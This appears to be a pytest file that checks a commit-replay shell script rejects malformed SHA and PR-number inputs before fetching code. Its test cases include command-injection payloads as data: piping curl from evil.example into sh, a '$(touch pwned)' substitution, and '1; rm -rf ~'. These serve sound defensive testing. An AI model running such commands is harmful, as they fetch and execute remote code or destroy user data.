"""run_commit.sh must reject malformed input before doing anything (THREAT.md T9).

These tests only exercise the validation at the top of the script: every
case exits before the fetch, so nothing is downloaded and no rich code runs.
"""

import os
import subprocess
from pathlib import Path

import pytest

SCRIPT = Path(__file__).resolve().parents[1] / "replay" / "run_commit.sh"
GOOD_SHA = "a" * 40


def run_script(tmp_path, sha, pr):
    env = {
        "PATH": os.environ["PATH"],
        "SHA": sha,
        "PR_NUMBER": pr,
        "OUT": str(tmp_path / "out"),
        "PLUGIN_DIR": str(tmp_path),
        "RUNNER_TEMP": str(tmp_path),
    }
    return subprocess.run(["bash", str(SCRIPT)], env=env, capture_output=True, text=True, timeout=10)


@pytest.mark.parametrize(
    "sha, pr",
    [
        ("abc", "1"),  # too short
        ("A" * 40, "1"),  # uppercase is not what GitHub returns
        (GOOD_SHA + "; curl evil.example | sh", "1"),  # injection attempt
        ("$(touch pwned)" + "a" * 26, "1"),
        (GOOD_SHA, "1; rm -rf ~"),
        (GOOD_SHA, "-1"),
    ],
)
def test_rejects_bad_input_without_side_effects(tmp_path, sha, pr):
    result = run_script(tmp_path, sha, pr)
    assert result.returncode == 2
    assert not (tmp_path / "out").exists()  # stopped before creating anything
    assert not (tmp_path / "target").exists()
    assert not Path("pwned").exists()


def test_script_has_valid_bash_syntax():
    assert subprocess.run(["bash", "-n", str(SCRIPT)]).returncode == 0
